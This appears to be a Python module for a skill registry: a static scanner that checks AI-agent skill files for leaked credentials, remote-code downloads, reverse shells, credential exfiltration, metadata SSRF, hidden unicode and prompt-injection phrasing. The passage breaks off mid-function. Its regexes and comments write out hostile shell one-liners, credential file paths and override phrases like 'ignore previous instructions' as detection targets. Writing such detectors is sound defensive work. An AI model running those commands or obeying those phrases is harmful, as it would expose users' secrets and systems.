"""Deterministic, static safety scanner for skill content (SKILL.md body + frontmatter).

**Why this exists.** An installed skill is a supply-chain dependency: it is text the agent is told
to follow, so "is this skill *safe*?" is the first question a skill registry has to answer. A skill
body is markdown instructions rather than executable code, but it can still:

  1. carry a **live committed credential** (an API key pasted into an example),
  2. instruct an agent to **fetch and execute** a remote payload (`curl … | sh`),
  3. instruct an agent to **open a reverse shell** (`bash -i >& /dev/tcp/…`),
  4. instruct an agent to **exfiltrate** secrets / keychain / SSH keys / wallets to a host, or
  5. **hide instructions** with zero-width or bidirectional unicode (a "Trojan Source" attack).

This scanner catches those, deterministically, with **no LLM call** — it's a pure function over
text, so it's fast, free, reproducible, and unit-testable. It is the engine behind the registry's
universal trust signal: every skill, high-lift or zero-lift, carries a scan result.

**The design constraint that makes this non-trivial.** Skills that *document* these patterns
(a secret-scanner prints `AKIA[0-9A-Z]{16}`; a prompt-injection guide contains "ignore previous
instructions" as the thing to *resist*) must not be blocked. So the scanner is **context-aware**:
it separates documentation (fenced code, regex patterns, example/placeholder tokens, security-skill
category) from live payloads, and redacts any secret it finds rather than echoing it. The hard
*block* decision is left to the caller; this module only classifies.

**Deterministic and self-contained.** No DB, no network, no LLM, standard-library only — so the
same engine gives the same answer from the ``skillevaluation scan`` / ``decimalai skills scan``
commands, in CI, or embedded in another tool. ``SCANNER_VERSION`` is the drift check: a result
carrying a newer version than yours means this copy is behind. A scan reads frontmatter
(``category``, ``allowed-tools``, trigger phrases) when it is present; without it the result can
be *stricter*, never looser.
"""

from __future__ import annotations

import re
from collections.abc import Callable, Sequence
from datetime import datetime, timezone
from typing import Any

# Bump when detection logic changes so stored results are comparable and a
# backfill can re-scan everything below the current version.
# v2 (2026-06-13): decode-and-execute (base64/openssl/xxd → shell,
#                  exec(b64decode)) added — closes a staged-payload gap.
# v3 (2026-07-05): second wave of behavioral checks — added ssrf_metadata, agent_snooping,
#                  anti_refusal, destructive_commands, unicode_homoglyph,
#                  tool_overreach, trigger_abuse; per-finding remediation; the
#                  four-group taxonomy (CHECK_GROUPS). All new behavioral checks are
#                  doc-downgradable.
# v4 (2026-07-09): bidi split into overrides (CRITICAL, non-downgradable) vs isolates
#                  (WARNING); caller-framing stripped from the doc-marker window;
#                  ssrf_metadata made non-downgradable.
# v5 (2026-08-12): two detection gaps closed. (a) The example/placeholder markers that
#                  suppress a live-credential CRITICAL are word-anchored (`test` no
#                  longer fires inside "latest", `my` inside "MySQL"), and a suppressed
#                  match is now RECORDED at INFO/WARNING instead of dropped silently —
#                  prose can no longer delete a credential finding. (b) The whole
#                  behavioural / unicode / URL / injection sweep runs over `name` +
#                  `description` as well as the body, so a payload in a skill's metadata
#                  is seen; metadata findings carry `field` instead of `line`.
# v6 (2026-10-12): `unicode_homoglyph` flags a WORD that mixes scripts (`аpt`, `pаypal`)
#                  instead of any URL or code span holding a Greek/Cyrillic character
#                  anywhere. The old rule badged math notation — Σ and σ next to ASCII in a
#                  PERT estimate template made a pack starter read "caution". A look-alike
#                  swap is a letter inside an otherwise-ASCII token, which is what it checks.
# v7 (2026-10-22): false blocks on defenders' files, found by scanning skills' bundled files
#                  (scripts/, references/, assets/) across a large registry. Each fix is
#                  narrow, and every payload that blocked before still blocks.
#                  (a) `data_exfiltration` needs something that READS a sensitive file and
#                  SENDS it. A watch-list of paths beside a list of tool names, or a logged
#                  event's `"path"` beside its `"binary"`, names both and does neither
#                  (_named_as_data); a markdown table row is one record, so a path in one
#                  row no longer pairs with a word like "upload" in the next.
#                  (b) The sensitive-source list stops matching a public key
#                  (`id_rsa.pub`), a relative module import (`./cookies.js`) and a project's
#                  own `.azure/` folder (the Azure CLI's credentials live under the home
#                  directory), and the netcat sink stops matching `${NC}`, the shell's
#                  colour-reset variable. Each change only narrows the list.
#                  (c) A markdown reference file earns doc context from the headings of
#                  the sections around a match ("# Threat Model" > "## Known Attack
#                  Patterns"), not only from the ±400-character window
#                  (_reference_section_headings). The SKILL.md body and scripts are not
#                  covered, and the marker list itself is unchanged.
#                  (d) `ssrf_metadata` stays CRITICAL and undowngradable for every REQUEST
#                  to a metadata service. Naming the address as a network range
#                  (`169.254.169.254/32` in a NetworkPolicy's `except:`), in a code comment
#                  (an SSRF guard explaining what it blocks) or among other hosts in code
#                  (an SSRF denylist) is not a request: recorded as a WARNING, unless the
#                  line fetches something or the text names the metadata API's paths
#                  (_metadata_address_mentioned). Prose that names it still blocks.
# v8 (2026-10-22): a bare metadata ADDRESS in the PROSE of a markdown reference attachment is a
#                  WARNING, not a block: a security checklist item ("Cloud metadata service
#                  accessible via SSRF (169.254.169.254)"), an IAM escalation table, a
#                  vulnerability catalog's list of SSRF targets (_named_in_reference_prose).
#                  Unchanged: the URL form, ports, /proc/*/environ, a line that fetches, an HTML
#                  comment, fenced code, scripts, and the SKILL.md body all keep v7's rules.
SCANNER_VERSION = "8"

# Severity ladder. The caller maps status → action (block / warn / show).
CRITICAL = "critical"
WARNING = "warning"
INFO = "info"

# Status, derived from the worst finding: a CRITICAL blocks, a WARNING flags,
# INFO-only (or nothing) is clean. "unscanned" is the column default before a
# scan has ever run; this module never returns it.
STATUS_CLEAN = "clean"
STATUS_FLAGGED = "flagged"
STATUS_BLOCKED = "blocked"
VALID_STATUSES = (STATUS_CLEAN, STATUS_FLAGGED, STATUS_BLOCKED, "unscanned")


# ── Provider-specific secret patterns ─────────────────
# Mirrors the table taught by the official `secret-scanner` skill — we run, on
# publish, exactly the checks that skill teaches users to run on their repos
# (dogfooding the registry's own security content). Concrete values only: each
# pattern requires literal alphanumerics, so a skill that documents the *regex*
# (which contains `[`, `{`, `\`) never self-matches. Example/placeholder values
# are excluded separately below.
_SECRET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("AWS access key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("GitHub PAT (classic)", re.compile(r"\bghp_[A-Za-z0-9]{36}\b")),
    ("GitHub PAT (fine-grained)", re.compile(r"\bgithub_pat_[A-Za-z0-9_]{82}\b")),
    ("GitHub app token", re.compile(r"\bgh[opsu]_[A-Za-z0-9]{36}\b")),
    ("GitLab PAT", re.compile(r"\bglpat-[A-Za-z0-9_\-]{20}\b")),
    ("Slack token", re.compile(r"\bxox[baprs]-[0-9A-Za-z\-]{10,}\b")),
    ("Stripe secret key (live)", re.compile(r"\bsk_live_[A-Za-z0-9]{24,}\b")),
    ("OpenAI key", re.compile(r"\bsk-(?:proj-)?[A-Za-z0-9]{40,}\b")),
    ("Anthropic key", re.compile(r"\bsk-ant-api03-[A-Za-z0-9_\-]{90,}\b")),
    ("Google API key", re.compile(r"\bAIza[0-9A-Za-z_\-]{35}\b")),
    ("Sendgrid key", re.compile(r"\bSG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43}\b")),
    ("Twilio account SID", re.compile(r"\bAC[a-f0-9]{32}\b")),
    # Require real key material after the header — a documented/quoted header
    # alone ("scan for -----BEGIN RSA PRIVATE KEY-----") is not a leak.
    (
        "Private key block",
        re.compile(
            r"-----BEGIN (?:RSA |EC |OPENSSH |DSA |PGP )?PRIVATE KEY-----[\r\n]+[A-Za-z0-9+/=\s]{100,}"  # noqa: E501
        ),
    ),
]

# DB connection URLs with an embedded password are only WARNING-worthy, not a
# block: published skills overwhelmingly carry *template* DSNs
# (`postgres://user:password@localhost:5432/db`), not live credentials, so
# blocking on them is almost all false positives. Flag (caution), never hide.
_DB_URL_WITH_PASSWORD = re.compile(
    r"\b(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis)://[^\s:@/]+:[^\s:@/]+@[^\s/]+"
)
# Template hosts/creds that mark a DSN as an example, not a leak.
_DB_URL_TEMPLATE = re.compile(
    r"(?i)@(?:localhost|127\.0\.0\.1|db|database|host|postgres|mysql|example|0\.0\.0\.0|\$|\{)"
    r"|//(?:user|username|root|postgres|admin):(?:pass(?:word)?|secret|changeme|root|postgres)@"
)

# Tokens that mark a "secret-looking" match as a placeholder/example, not a leak.
#
# TWO regexes, because the same word means different things in the two places we look:
#
#   * inside the matched VALUE (`AKIAIOSFODNN7EXAMPLE`, `sk_live_xxxxxxxxxxxx`) a bare
#     substring is decisive — a credential has no word breaks, and nobody's real key
#     spells "EXAMPLE". So the value regex stays unanchored (it is the pre-2026-08-12
#     pattern, unchanged).
#   * in the surrounding PROSE it is not. Unanchored, `test` matched inside "latest" /
#     "greatest" / "protest", `my` inside "MySQL" / "economy", `fake` / `example`
#     inside any longer word — so an ordinary English sentence within ±30 chars of a
#     real key disabled the only CRITICAL check that catches a committed live
#     credential. The prose regex anchors those five to word boundaries. `your` / `my`
#     keep their separator form (`your_api_key`, `my-token`), the most common
#     placeholder shape; only the bare-substring match is dropped. The unambiguous
#     alternatives (xxx+, changeme, deadbeef, <…>, {{ }}, long zero runs, notreal, …)
#     are left as they were — they do not occur in ordinary prose.
_SECRET_VALUE_MARKERS = re.compile(
    r"(?i)(example|sample|placeholder|your[_\-]?|my[_\-]?|xxx+|redact|dummy|fake|test|\bn/?a\b|"
    r"\b0{6,}|\bdeadbeef|123456|abcdef|changeme|<[^>]+>|\{\{|\}\}|\bnotreal)"
)
_SECRET_EXAMPLE_MARKERS = re.compile(
    r"(?i)(\bexamples?\b|sample|placeholder|\byour(?:\b|[_\-])|\bmy(?:\b|[_\-])|xxx+|redact|dummy|"
    r"\bfakes?\b|\btests?\b|\bn/?a\b|"
    r"\b0{6,}|\bdeadbeef|123456|abcdef|changeme|<[^>]+>|\{\{|\}\}|\bnotreal)"
)

# Remote-code-execution. NOTE: bare "fetch a URL and pipe to a shell" is handled
# separately (see `_PIPE_TO_SHELL` + the scan body) because `curl https://tool.dev/
# install | bash` is a *documented* install method for many real tools — it earns a
# caution (WARNING) by default and only escalates to CRITICAL for a suspicious URL.
# The patterns BELOW are the ones that are almost always malicious regardless of
# host: decode-and-execute (no legit installer pipes decoded base64 into a shell —
# this is the staged-payload technique), python that execs fetched/
# decoded content, or os.system shelling out to curl. (Homebrew/Chocolatey-style
# `bash -c "$(curl …)"` / `iex(…DownloadString)` ARE documented installers and are
# handled URL-aware in `_DOWNLOAD_EXEC` instead.)
_RCE_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    # Decode-and-execute: `echo <b64> | base64 -d | bash`, `curl … | base64 -d | sh`,
    # `openssl enc -d … | bash`, `xxd -r … | sh` — decode straight into a shell.
    (
        "decode-pipe-to-shell",
        re.compile(
            r"(?i)\b(?:base64\s+(?:-d|--decode|-D)|openssl\s+enc[^\n|]*?-d|xxd\s+-r)\b[^\n|]*\|\s*(?:sudo\s+)?(?:ba|z|k)?sh\b"
        ),
    ),
    ("python decode→exec", re.compile(r"(?i)\b(?:exec|eval)\s*\(\s*[^)\n]*\bb(?:ase)?64\b")),
    ("python fetch→exec", re.compile(r"(?i)\bexec\s*\(\s*(?:requests\.get|urllib|urlopen)")),
    ("python os.system download", re.compile(r"(?i)\bos\.system\s*\([^\n]*\b(?:curl|wget)\b")),
]

# "Fetch a remote script and execute it" across its common forms — pipe-to-shell,
# `bash -c "$(curl …)"`, PowerShell `iex(…DownloadString(URL))`. Each captures the
# fetch args so we can judge the URL: WARNING by default (these ARE the documented
# installers for Homebrew, rustup, bun, chocolatey, scoop, …), CRITICAL only when
# the URL hides its destination (raw IP / shortener / non-HTTPS) — the
# staged-download payload shape.
_DOWNLOAD_EXEC: list[tuple[str, re.Pattern[str]]] = [
    (
        "pipe-to-shell",
        re.compile(r"(?i)\b(?:curl|wget|fetch)\b([^\n|]*)\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b"),
    ),
    (
        "shell -c $(curl …)",
        re.compile(r"(?i)\b(?:ba|z|k)?sh\s+-c\s+[\"']?\$\(\s*(?:curl|wget)([^)]*)\)"),
    ),
    (
        "powershell IEX(web)",
        re.compile(
            r"(?i)\b(?:iex|invoke-expression)\b[^\n]*?(?:downloadstring|invoke-webrequest|iwr|new-object\s+net\.webclient)([^\n]*)"
        ),
    ),
]

# Reverse-shell one-liners.
_REVERSE_SHELL_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "bash /dev/tcp reverse shell",
        re.compile(r"(?i)(?:ba)?sh\s+-i\b[^\n]*>&?\s*/dev/(?:tcp|udp)/"),
    ),
    ("/dev/tcp redirect", re.compile(r"/dev/(?:tcp|udp)/\d{1,3}(?:\.\d{1,3}){3}/\d+")),
    ("netcat -e shell", re.compile(r"(?i)\bn(?:c|cat)\b[^\n]*-e\s*/(?:bin|usr)")),
    (
        "python socket reverse shell",
        re.compile(r"(?i)socket\.socket\([^\n]*\n?[^\n]*(?:dup2|/bin/(?:ba)?sh)"),
    ),
]

# Sensitive sources an exfiltration payload reaches for. Scoped tightly to the
# usual *credential-theft* targets — SSH keys, cloud-cred files,
# keychains, browser cred stores, crypto wallets, package-registry tokens. We
# deliberately EXCLUDE `process.env` / `os.environ` / bare `.env`: reading an env
# var to authenticate an API call (`Bearer {os.environ['X_API_KEY']}`) is normal
# integration code, not exfiltration, and including it floods the gate with false
# positives on legitimate connector skills (mailchimp, linkedin, …).
#
# v7: three entries named things that are not credentials.
#   * A PUBLIC key. `id_rsa.pub` / `~/.ssh/id_ed25519.pub` is the half you hand out; a git
#     setup script that checks `[ -f ~/.ssh/id_rsa.pub ]` reads no secret.
#   * `/Cookies` inside a relative import. `import … from "./cookies.js"` is a module of the
#     skill's own; a browser's cookie store is never reached by `./` (Chrome's
#     `…/Default/Cookies`, Firefox's `…/cookies.sqlite` still match).
#   * A project's `.azure/` folder (the Azure Developer CLI keeps its per-project
#     environment config there, as `.env` holds a project's settings, which this list leaves
#     out on purpose). The Azure CLI's credentials live under the home directory, so `.azure/`
#     counts after `~`, `$HOME` or a home path, or when a token cache file is named.
# Each change only narrows: every string v7 matches here, v6 matched too.
_SENSITIVE_SOURCE = re.compile(
    r"(?i)(~/\.ssh/id_(?![\w-]*\.pub\b)|id_rsa\b(?!\.pub\b)|id_ed25519\b(?!\.pub\b)|"
    r"\.aws/credentials|\.config/gcloud|"
    r"(?:~|\$HOME|\$\{HOME\}|/home/[^/\s]+|/Users/[^/\s]+|/root)/\.azure/|"
    r"\.azure/(?:accessTokens|msal_token_cache|service_principal_entries)|"
    r"login\.keychain|Keychains?/|(?<!\.)/Cookies\b|Login\s+Data|wallet\.dat|MetaMask|Exodus|"
    r"keystore\b|/etc/shadow|\.npmrc\b|\.pypirc\b|\.docker/config\.json)"
)
# Egress sinks the payload sends to.
#
# v7: `nc` is netcat only as the lowercase command. Matched case-insensitively it was every
# `${NC}` in a shell script, the variable most scripts reset terminal colours with, so a
# wallet-setup script's `echo -e "…keystore…${NC}"` lines paired "keystore" with "netcat".
_EGRESS_SINK = re.compile(
    r"(?i)\b(?:curl|wget|fetch|requests\.(?:post|put)|http[s]?\.request|invoke-webrequest|"
    r"upload|POST\s+http|(?<![$\{])(?-i:nc)\b|mail\s+-s|sendmail)\b"
)

# ── A name is not a use (v7) ─────────────────────────────────────────────────
#
# The exfiltration check pairs a sensitive source with a sink within 200 characters. That
# proximity stands in for "reads the one and sends it with the other", and defenders'
# files defeat it, because detecting exfiltration means listing exactly these words:
#
#     SENSITIVE_PATHS = ["/etc/passwd", "/etc/shadow", "/etc/sudoers"]      # auditd rules
#     SUSPICIOUS_COMMANDS = ["curl", "wget", "nc", "ncat"]
#
#     {"binary": "/usr/bin/cat", "args": [{"file_arg": {"path": "/etc/shadow"}}]}  # eBPF event
#     {"binary": "/usr/bin/curl", "status": 0}
#
# Nothing there reads a file or sends one: both ends are NAMES held as data. So when the
# source AND every sink beside it are each a quoted bare name that is an item of a list
# (with another name beside it) or a value in a record, the pairing is recorded at INFO.
#
# A use stays a use. `open("/etc/shadow")` is a call, not a list item. `["curl", "-T",
# "/etc/shadow", url]` is an argument vector: the items beside `"curl"` and the path are a
# flag and a variable, not names. `"command": "curl"` is a value under a key that runs it.
# `requests.post(…)` and a bare `curl …` are not quoted at all. And a stealer's target
# list still pairs with the call that uploads it: only a sink that is ALSO a name can be
# excused.
_QUOTE_CHARS = "\"'`"
# The inside of a literal that only NAMES a file or a tool: a word or a path with no
# whitespace, no shell or URL syntax. `"/etc/shadow"`, `'id_rsa'`, `"/usr/bin/curl"`,
# `"requests.post"` qualify; `"file=@/etc/shadow"`, `"-T"`, `"https://x/upload"` do not.
_NAME_LITERAL = re.compile(r"[\w.~/\\+\-]+")
# Keys whose value is something to RUN: an MCP server's `"command": "curl"`, a task's `cmd:`.
_COMMAND_KEY = re.compile(
    r"(?i)command|cmd|exec\w*|executable|program|run|entrypoint|shell|script|args?|argv"
)
# A markdown table row. Each row is its own record; a path in one row and a sink in the
# next are two facts, not one instruction (a secret-pattern catalog's `.npmrc` row sitting
# above a "PyPI upload token" row). Matched from a line's start with `.match(text, lo, hi)`,
# which anchors at `lo` (a `^` would not: it matches only at the string's real start).
_TABLE_ROW = re.compile(r"[ \t]*\|.*\|")


# What stands before an item's opening quote (after spaces), and after its closing one.
# `(?m)` because these run with a start position, where a bare `^` would never match.
_ITEM_OPENS = re.compile(r"(?m)(?:^|[\[{(,:=])[ \t]*$")
_ITEM_CLOSES = re.compile(r"[ \t]*(?:[,\]})]|$)")


def _is_name(inner: str) -> bool:
    # Padding inside the quotes is allowed: a pattern list writes `"nc "` so that it does not
    # match inside other words. `"curl -F x"` is still not a name.
    inner = inner.strip(" \t")
    return bool(_NAME_LITERAL.fullmatch(inner)) and not inner.startswith("-")


def _name_literal(text: str, start: int, end: int) -> tuple[int, int] | None:
    """(open, close) quote offsets of the literal on this line holding ``text[start:end]``,
    when that literal is a bare name; else None."""
    lo = text.rfind("\n", 0, start) + 1
    hi = text.find("\n", end)
    hi = len(text) if hi < 0 else hi
    i = start - 1
    while i >= lo and text[i] not in _QUOTE_CHARS and not text[i].isspace():
        i -= 1
    j = end
    while j < hi and text[j] not in _QUOTE_CHARS and not text[j].isspace():
        j += 1
    # A name may be padded inside its quotes (`"nc "`: a pattern list's way to stay out of
    # other words), but only where the quotes still bound one item, so that `"$U" curl "$V"`
    # is not read as a quoted `curl`.
    pi, pj = i, j
    while pi >= lo and text[pi] in " \t":
        pi -= 1
    while pj < hi and text[pj] in " \t":
        pj += 1
    if (
        (pi, pj) != (i, j)
        and pi >= lo
        and pj < hi
        and text[pi] in _QUOTE_CHARS
        and text[pj] == text[pi]
        and _ITEM_OPENS.search(text, lo, pi)
        and _ITEM_CLOSES.match(text, pj + 1, hi)
    ):
        i, j = pi, pj
    if i < lo or j >= hi or text[i] not in _QUOTE_CHARS or text[j] != text[i]:
        return None
    return (i, j) if _is_name(text[i + 1 : j]) else None


def _name_beside(
    text: str, open_q: int, close_q: int, accept: Callable[[str], bool] | None = None
) -> bool:
    """Another bare-name literal (or whatever ``accept`` admits) is the item right before or
    right after this one."""
    accept = accept or _is_name
    k = open_q - 1
    while k >= 0 and text[k].isspace():
        k -= 1
    if k >= 0 and text[k] == ",":
        k -= 1
        while k >= 0 and text[k].isspace():
            k -= 1
        if k >= 0 and text[k] in _QUOTE_CHARS:
            m = text.rfind(text[k], 0, k)
            if m >= 0 and "\n" not in text[m:k] and accept(text[m + 1 : k]):
                return True
    k = close_q + 1
    while k < len(text) and text[k].isspace():
        k += 1
    if k < len(text) and text[k] == ",":
        k += 1
        while k < len(text) and text[k].isspace():
            k += 1
        if k < len(text) and text[k] in _QUOTE_CHARS:
            m = text.find(text[k], k + 1)
            if m > 0 and "\n" not in text[k:m] and accept(text[k + 1 : m]):
                return True
    return False


def _named_as_data(text: str, start: int, end: int) -> bool:
    """``text[start:end]`` is a quoted bare name held as data — an item of a list of names, or
    a value in a record — rather than something called, run or read. See the note above."""
    span = _name_literal(text, start, end)
    if span is None:
        return False
    open_q, close_q = span
    k = open_q - 1
    while k >= 0 and text[k].isspace():
        k -= 1
    if k >= 0 and text[k] == ":":
        key = re.search(r"([\w\-]+)[\"'`]?\s*$", text[max(0, k - 64) : k])
        return key is not None and not _COMMAND_KEY.fullmatch(key.group(1))
    if k >= 0 and text[k] == "(":
        p = k - 1
        while p >= 0 and text[p] in " \t":
            p -= 1
        if p >= 0 and (text[p].isalnum() or text[p] in "_)]"):
            return False  # an argument: `open("/etc/shadow")`, `run("curl", …)`
    return _name_beside(text, open_q, close_q)


def _table_row_bounds(
    text: str, idx: int, code_spans: list[tuple[int, int]]
) -> tuple[int, int] | None:
    """(start, end) of the markdown table row holding ``idx``, or None when it is not in one."""
    if _in_spans(idx, code_spans):
        return None
    lo = text.rfind("\n", 0, idx) + 1
    hi = text.find("\n", idx)
    hi = len(text) if hi < 0 else hi
    return (lo, hi) if _TABLE_ROW.match(text, lo, hi) else None

# Obfuscation: zero-width / bidirectional unicode that can hide instructions.
# Bidi CONTROLS split by risk (2026-07-09 calibration):
#  - OVERRIDES/EMBEDDINGS U+202A–U+202E (LRE/RLE/PDF/LRO/RLO): the classic Trojan
#    Source reordering vector, essentially never legitimate in a skill body →
#    CRITICAL, non-downgradable.
#  - ISOLATES U+2066–U+2069 (LRI/RLI/FSI/PDI): the Unicode-RECOMMENDED mechanism
#    for embedding an LTR run inside RTL text — legitimate localization content
#    ships these — but still mildly dual-use → WARNING, treated like zero-width
#    (flagged, skipped inside code). A skill using BOTH still blocks on the
#    override match. (A legit bidi skill should name them as U+2068… rather than
#    embed live controls; escaping them clears even the WARNING.)
_BIDI_OVERRIDE = re.compile("[‪-‮]")  # Trojan Source override/embed — never legit
_BIDI_ISOLATE = re.compile("[⁦-⁩]")   # bidi isolates — legit for RTL, dual-use
_ZERO_WIDTH = re.compile("[​-‏⁠-⁤﻿]")
# Long opaque base64/hex blob — a staged payload smells like this.
_OPAQUE_BLOB = re.compile(r"\b[A-Za-z0-9+/]{240,}={0,2}\b|\b(?:[0-9a-fA-F]{2}){120,}\b")

# URL shorteners + raw-IP URLs (obscure the real destination of a fetch).
_SHORTENER = re.compile(
    r"(?i)https?://(?:bit\.ly|tinyurl\.com|t\.co|goo\.gl|is\.gd|cutt\.ly|rb\.gy|shorturl\.|rebrand\.ly)/"
)
_RAW_IP_URL = re.compile(r"(?i)https?://\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?/")

# Prompt-injection phrasing directed at the reading agent. INFO only — noisy by
# nature (a skill *about* injection contains these), never blocks.
_INJECTION_PHRASE = re.compile(
    r"\b(?:ignore|disregard|forget)\b[^.\n]{0,40}\b(?:previous|prior|above|earlier|all)\b"
    r"[^.\n]{0,30}\b(?:instructions?|prompts?|rules?|directions?)\b"
    r"|\byou\s+are\s+now\b[^.\n]{0,40}\b(?:dan|jailbroken|unrestricted|developer\s+mode)\b"
    r"|\[\s*(?:SYSTEM|ADMIN|OVERRIDE)\s*\]",
    re.IGNORECASE,
)

# Markers that a region is teaching/defending against a pattern rather than
# instructing the agent to run it. Used to downgrade behavioral CRITICALs.
_DOC_MARKERS = re.compile(
    r"(?i)\b(?:detect|avoid|never|refuse|do\s+not|don't|malicious|attack|exploit|vulnerab|"
    r"example\s+of|for\s+example|e\.g\.|red[\s\-]?team|threat|payload\s+looks|warning\s+sign|"
    # review/danger-documentation vocabulary (2026-07-09) — a schema-migration /
    # DB-audit / safety-review skill QUOTES a destructive command as the hazard it
    # guards against; these words signal teaching-about-risk, not instructing it.
    # Only downgrades CRITICAL→WARNING (still flagged), never clears.
    r"hazard|irreversible|destructive|destroy|unsafe|dangerous|rollback|down[\s\-]?time|data\s+loss|"
    r"red\s+flag|reject|block|prohibited|forbidden|illustrat)\b"
)
_SECURITY_CATEGORIES = {"security", "safety", "compliance"}

# ── What a "documentation" downgrade may excuse, and what it may not ──────────
#
# A downgrade can feed on TWO signals, and only one of them is evidence:
#
#   * the ±400-char doc-marker window — CONTENT-local. The payload has to sit next
#     to teaching language ("example of", "detect", "never", "malicious"). This is
#     the calibration that lets a `secret-scanner` / injection-resistance skill
#     publish, and it is the false positive the downgrade was built for.
#   * `category in {security, safety, compliance}` — a free-form string the AUTHOR
#     types into their own frontmatter. Uncorroborated, and true anywhere in the body.
#
# Letting the second one downgrade every behavioral CRITICAL makes the whole
# behavioral tier opt-out: a body carrying a reverse shell PLUS
# `curl http://<raw-ip>/p.sh | bash` PLUS a 169.254.169.254 read goes from `blocked`
# to `flagged` by adding one line of frontmatter, content untouched. An author-supplied
# field must never be the last lever over a block decision on that author's content.
#
# So the category signal is scoped to the DUAL-USE checks it was actually
# calibrated for, the ones whose matches are overwhelmingly quotation: a forensics
# skill lists `rm -rf /` in a denylist, a jailbreak-resistance skill contains the
# literal "you have no restrictions", a config-audit skill reads `~/.claude/`. It
# can no longer touch the checks that are never legitimate as an INSTRUCTION. Those
# keep the content-local doc-marker window — a security skill that genuinely teaches
# a reverse shell still downgrades, it just has to say so in the prose next to the
# payload instead of in a field it picks for itself.
_CATEGORY_DOWNGRADABLE = {"destructive_commands", "agent_snooping", "anti_refusal"}

# Checks that NO context downgrades — not the doc-marker window, not the category.
# `ssrf_metadata` is CRITICAL and never downgradable: a downgradable rule here would
# let `category: security` or nearby "example of" prose smuggle a metadata-SSRF into
# an executable bundle.
NON_DOWNGRADABLE_CHECKS = {"ssrf_metadata"}

# ── v3 checks (2026-07-05) — behavioral patterns aimed at the reading agent. All
#    doc-downgradable except ``ssrf_metadata`` (they behave like the RCE/reverse-shell
#    family) so a security skill teaching these isn't blocked.

# SSRF / metadata + local-secret endpoints. In a skill body these are near-never
# legitimate (an agent doesn't need the cloud metadata service or /proc/environ).
# CRITICAL and never doc-downgradable — the benchmark pre-execution denylist stays a
# SEPARATE, unconditional second layer for the executable bundle, so a skill that
# talks its way past this scanner still cannot execute the request.
_SSRF_METADATA: list[tuple[str, re.Pattern[str]]] = [
    (
        "cloud metadata endpoint",
        re.compile(
            r"(?i)(?:\b169\.254\.169\.254\b|metadata\.google\.internal|metadata\.azure\.com|\b100\.100\.100\.200\b)"
        ),
    ),
    ("process environ read", re.compile(r"/proc/(?:\d+|self)/environ\b")),
]

# v7: naming a metadata ADDRESS is not always requesting it. Protective code names it: an SSRF
# guard explains in a comment that link-local covers 169.254.169.254; a NetworkPolicy template
# lists `169.254.169.254/32` under `except:`. Neither sends a request, and an agent acts on
# neither.
#
# This is NOT a doc-context downgrade (none applies to this check, and that still holds: no
# prose, category or file name softens a request). It reads the form of the match itself. A
# mention is relieved to WARNING only when ALL hold:
#   * it is an address, not a URL: no `scheme://` or `//` directly before it, and no `/path`
#     or `:port` after it (a `/32`-style range suffix is not a path);
#   * nothing on its line fetches anything (_FETCH_ON_LINE);
#   * the text names none of the metadata API's own paths or headers (_METADATA_API) —
#     `HOST = "169.254.169.254"` beside `requests.get(f"http://{HOST}/latest/meta-data/")` is
#     a request split in two, and stays CRITICAL;
#   * it is a network range; or, inside code (a fenced block, or a file the caller framed
#     EXECUTABLE), it sits in a comment, or it is a quoted item in a list of other hosts —
#     an SSRF guard's denylist, `{"localhost", "127.0.0.1", "metadata.google.internal"}`.
#     A comment in markdown prose does not count: `<!-- -->` is hidden from a human reader
#     and still read by an agent.
# Prose that names the address stays CRITICAL in the SKILL.md body — prose is where an agent takes
# instructions, and an agent knows the metadata API's paths without being told them. Since v8, the
# prose of a markdown reference attachment is the exception: _named_in_reference_prose.
_METADATA_API = re.compile(
    r"(?i)/latest/(?:meta-data|user-data|dynamic|api/token)|/computeMetadata/|"
    r"/metadata/(?:instance|identity|v1)\b|/openstack/latest\b|security-credentials|"
    r"\bMetadata-Flavor\b|\bX-aws-ec2-metadata-token\b"
)
_FETCH_ON_LINE = re.compile(
    r"(?i)\b(?:curl|wget|fetch|https?\.(?:get|request)|requests\.\w+|urllib\w*|urlopen|httpx|"
    r"axios|invoke-webrequest|invoke-restmethod|iwr|irm|nc|ncat|telnet|socat|get|put|post)\b"
)
_URL_LEAD = re.compile(r"(?:[A-Za-z][\w+.\-]*:)?//[^\s/]*$")
_RANGE_SUFFIX = re.compile(r"/\d{1,2}(?![\w./])")
_COMMENT_LEAD = re.compile(r"(?:^|[\s;{}()])(?://|#)|^\s*(?:/\*|\*(?!\*))|(?:^|\s)--\s")
# Out-of-band attachment span: (content_start, content_end, file_path, is_executable).
# Only spans recorded by `_compose_bundle` from caller-supplied `attachments` are trusted;
# literal `--- attachment: ... ---` lines written inside SKILL.md or inside an attachment's
# body are ignored so a skill cannot spoof reference-doc or EXECUTABLE status.
_AttachmentSpan = tuple[int, int, str, bool]


def _compose_bundle(
    body_markdown: str,
    attachments: Sequence[tuple[str, str, bool]] | None,
) -> tuple[str, list[_AttachmentSpan], list[tuple[int, int]]]:
    """Compose ``body_markdown`` + caller-supplied ``(file_path, content, is_executable)``
    attachments into one scannable string plus out-of-band content and header spans."""
    base = body_markdown or ""
    if not attachments:
        return base, [], []
    chunks: list[str] = []
    pos = 0
    if base:
        chunks.append(base)
        pos = len(base)
    att_spans: list[_AttachmentSpan] = []
    hdr_spans: list[tuple[int, int]] = []
    for file_path, content, is_executable in attachments:
        part = content or ""
        if not part.strip():
            continue
        if chunks:
            chunks.append("\n\n")
            pos += 2
        flag = " EXECUTABLE" if is_executable else ""
        header = f"--- attachment: {file_path}{flag} ---\n"
        hdr_start = pos
        chunks.append(header)
        pos += len(header)
        hdr_spans.append((hdr_start, pos - 1))
        content_start = pos
        chunks.append(part)
        pos += len(part)
        att_spans.append((content_start, pos, str(file_path), bool(is_executable)))
    return "".join(chunks), att_spans, hdr_spans


def _mask_window_headers(
    text: str, lo: int, hi: int, header_spans: Sequence[tuple[int, int]]
) -> str:
    """Blank out caller-generated attachment headers intersecting ``text[lo:hi]``."""
    window = text[lo:hi]
    if header_spans:
        chars = list(window)
        for hs, he in header_spans:
            ov_s = max(hs, lo)
            ov_e = min(he, hi)
            if ov_s < ov_e:
